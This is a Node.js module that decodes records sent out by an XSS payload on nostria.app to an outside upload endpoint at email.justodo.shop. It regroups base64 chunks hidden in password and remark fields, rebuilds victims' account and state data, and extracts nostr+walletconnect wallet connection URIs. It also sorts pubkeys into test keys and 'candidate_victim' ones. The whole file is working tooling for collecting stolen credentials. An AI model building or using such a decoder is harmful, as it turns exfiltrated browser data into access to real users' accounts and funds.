'use strict';

// NX80205 exfil decoder: records written by the nostria.app XSS payload into
// email.justodo.shop /api/outlook-upload-accounts (remark + password chunks).
//
// Payload format (from i80416 payload_js.txt):
//   email   = nx80205-<ts36>-<i>-<rand>@x.invalid
//   password= base64 chunk i (3000 chars each)
//   remark  = NX80205|<i>|<N>|<b64len>|<victim pubkey>|<email>
// Concatenated base64 decodes to JSON {a:nostria-accounts, s:nostria-state, u:href, t:ts}.

const crypto = require('crypto');

// Pubkeys explicitly named as self-test data in the current intent.
const EXPLICIT_SELFTEST_PUBKEYS = new Set([
  '45581908df4e95fca941f934fb04229a8de82eb76965d16a5e99c17aadb1117a',
  '140240c616a0b035da8da94a34e6b7f9a5b6076728806670923ba3c402c0eedf',
  'e9fd31e6b578af51089fbd765468f1957d19204ca009b88516340dfc8bc32e4c',
]);

// Other local/self-test keys seen in this task's earlier runs; never treat as real victims.
const KNOWN_LOCAL_TEST_PUBKEYS = new Set([
  '19659e0e725f8edd356e005f27d6e6a94cebe026ca241e039b0ff87bb6d38a27', // article author (controlled)
  '1e5f188c9ca1353ee5a9f6265500c2c7607d584e25e52c0f15fef5847d8b9a27', // i79286 victim-probe
  '9a23943d103d287d903325b9ea5648099fc09dc559f064e8b90cbc547c0e73de', // i80310 self victim
  'ee3b05d0d61535cefc59611e0521764f153b8f05d9890464e43944e2059a4ce3', // i80310 attacker
  '4732b5002f47e4744811bd0eab976c67d1fc5ffe9b669bbfd12459ecf346af91', // i80444 self victim
  'c8d88473a5ff2e726aeecd41c380ae3bb5b4e5b2b22d59e978147f8ef50cb6dd', // i80444 attacker
  'e895d0420df8e34203fe43822e4307759d2b461b99c4680097862b32859b21f7', // i80310 mock wallet
  '8b419e48c24aa19299f591230cc134df956c1d50fb17c87054ce51406091ea59', // i80444 mock wallet
]);

function classifyPubkey(pk, extraSelftest) {
  const p = (pk || '').toLowerCase();
  if (EXPLICIT_SELFTEST_PUBKEYS.has(p)) return 'selftest_explicit';
  if (KNOWN_LOCAL_TEST_PUBKEYS.has(p)) return 'selftest_known_local';
  if (Array.isArray(extraSelftest) && extraSelftest.map((x) => String(x).toLowerCase()).includes(p)) return 'selftest_explicit';
  return 'candidate_victim';
}

function parseRemark(remark) {
  if (typeof remark !== 'string' || !remark.startsWith('NX80205|')) return null;
  const parts = remark.split('|');
  if (parts.length < 6) return null;
  const i = Number(parts[1]);
  const n = Number(parts[2]);
  const blen = Number(parts[3]);
  const pubkey = (parts[4] || '').toLowerCase();
  const email = parts[5] || '';
  if (!Number.isInteger(i) || !Number.isInteger(n) || i < 0 || n <= 0) return null;
  return { i, n, blen, pubkey, email };
}

function parseTimeMs(s) {
  if (!s) return 0;
  const str = String(s).trim().replace(' ', 'T') + (/[zZ]|[+-]\d\d:?\d\d$/.test(String(s)) ? '' : 'Z');
  const t = Date.parse(str);
  return Number.isFinite(t) ? t : 0;
}

// items: objects from /api/outlook-upload-accounts (fields id, email, password, remark, created_at)
// The payload generates a fresh per-chunk email, so chunks are clustered by
// pubkey + chunk count + total length plus time proximity (300s).
function groupRecords(items) {
  const parsed = [];
  for (const it of items) {
    const p = parseRemark(it.remark);
    if (!p) continue;
    parsed.push({
      id: it.id, email: it.email, password: it.password || '',
      created_at: it.created_at, ts: parseTimeMs(it.created_at),
      ...p,
    });
  }
  parsed.sort((a, b) => (a.ts - b.ts) || (a.id - b.id));

  const buckets = new Map();
  const allGroups = [];
  for (const rec of parsed) {
    const baseKey = `${rec.pubkey}|${rec.n}|${rec.blen}`;
    let arr = buckets.get(baseKey);
    if (!arr) { arr = []; buckets.set(baseKey, arr); }
    let g = arr.find((gr) => Math.abs(gr.ts_max - rec.ts) <= 300000 && !gr.chunks.has(rec.i));
    if (!g) {
      g = {
        baseKey, pubkey: rec.pubkey, n: rec.n, blen: rec.blen,
        chunks: new Map(), records: [], ts_min: rec.ts, ts_max: rec.ts, maxId: 0,
      };
      arr.push(g);
      allGroups.push(g);
    }
    g.records.push({
      id: rec.id, email: rec.email, created_at: rec.created_at,
      i: rec.i, chunk_len: rec.password.length, remark: rec.remark, ts: rec.ts,
    });
    if (rec.ts < g.ts_min) g.ts_min = rec.ts;
    if (rec.ts > g.ts_max) g.ts_max = rec.ts;
    if (rec.id > g.maxId) g.maxId = rec.id;
    const prev = g.chunks.get(rec.i);
    if (!prev || rec.id > prev.id) {
      g.chunks.set(rec.i, { id: rec.id, data: rec.password, len: rec.password.length, ts: rec.ts });
    }
  }
  for (const g of allGroups) {
    const firstRec = g.records.slice().sort((a, b) => a.id - b.id)[0];
    g.group_id = `${g.pubkey.slice(0, 16)}-${g.n}-${g.blen}-${firstRec ? firstRec.id : 0}`;
    g.key = g.group_id;
  }
  allGroups.sort((a, b) => a.ts_min - b.ts_min || a.maxId - b.maxId);
  return allGroups;
}

function deepFindNwc(obj, path = '$', out = []) {
  if (obj == null) return out;
  if (typeof obj === 'string') {
    if (obj.startsWith('nostr+walletconnect://')) out.push({ path, uri: obj });
    return out;
  }
  if (typeof obj !== 'object') return out;
  if (Array.isArray(obj)) {
    for (let i = 0; i < obj.length; i++) deepFindNwc(obj[i], `${path}[${i}]`, out);
    return out;
  }
  for (const [k, v] of Object.entries(obj)) deepFindNwc(v, `${path}.${k}`, out);
  return out;
}

function extractNwcUris(state) {
  const out = [];
  if (!state || typeof state !== 'object') return out;
  for (const [statePubkey, st] of Object.entries(state)) {
    if (!st || typeof st !== 'object') continue;
    const wallets = st.wallets;
    if (!wallets || typeof wallets !== 'object') continue;
    for (const [wid, w] of Object.entries(wallets)) {
      if (!w || typeof w !== 'object') continue;
      const conns = Array.isArray(w.connections) ? w.connections : [];
      for (const c of conns) {
        if (typeof c === 'string' && c.startsWith('nostr+walletconnect://')) {
          out.push({ state_pubkey: statePubkey, wallet_id: wid, wallet_name: w.name || null, uri: c, source: 'state.wallets.connections' });
        }
      }
    }
  }
  const seen = new Set(out.map((x) => x.uri));
  const deep = deepFindNwc(state);
  for (const d of deep) {
    if (!seen.has(d.uri)) {
      seen.add(d.uri);
      out.push({ state_pubkey: null, wallet_id: null, wallet_name: null, uri: d.uri, source: 'deep_scan:' + d.path });
    }
  }
  return out;
}

function reassembleRun(group) {
  const have = [];
  for (let i = 0; i < group.n; i++) if (group.chunks.has(i)) have.push(i);
  if (have.length !== group.n) {
    return { complete: false, reason: 'missing_chunks', have: have.length, need: group.n, present_indices: have };
  }
  let b64 = '';
  for (let i = 0; i < group.n; i++) b64 += group.chunks.get(i).data;
  if (group.blen && b64.length !== group.blen) {
    return { complete: false, reason: 'length_mismatch', got_len: b64.length, expected_len: group.blen, have: have.length, need: group.n };
  }
  let decodedStr;
  try {
    decodedStr = Buffer.from(b64, 'base64').toString('utf8');
  } catch (e) {
    return { complete: false, reason: 'base64_decode_error', error: String(e) };
  }
  let data;
  try {
    data = JSON.parse(decodedStr);
  } catch (e) {
    return { complete: false, reason: 'json_parse_error', error: String(e), preview: decodedStr.slice(0, 200) };
  }
  let accounts = null;
  try { accounts = JSON.parse(data.a); } catch (e) {}
  let state = null;
  try { state = JSON.parse(data.s); } catch (e) {}
  const nwc = extractNwcUris(state);
  return {
    complete: true,
    b64_len: b64.length,
    decoded: data,
    accounts,
    state,
    nwc,
    meta: {
      pubkey_from_remark: group.pubkey,
      account_pubkeys: Array.isArray(accounts) ? accounts.map((a) => a && a.pubkey).filter(Boolean) : [],
      state_keys: state && typeof state === 'object' ? Object.keys(state) : [],
      url: data.u || null,
      exfil_ts: data.t || null,
    },
  };
}

function sha256Hex(s) {
  return crypto.createHash('sha256').update(String(s)).digest('hex');
}

module.exports = {
  EXPLICIT_SELFTEST_PUBKEYS,
  KNOWN_LOCAL_TEST_PUBKEYS,
  classifyPubkey,
  parseRemark,
  parseTimeMs,
  groupRecords,
  reassembleRun,
  extractNwcUris,
  deepFindNwc,
  sha256Hex,
};
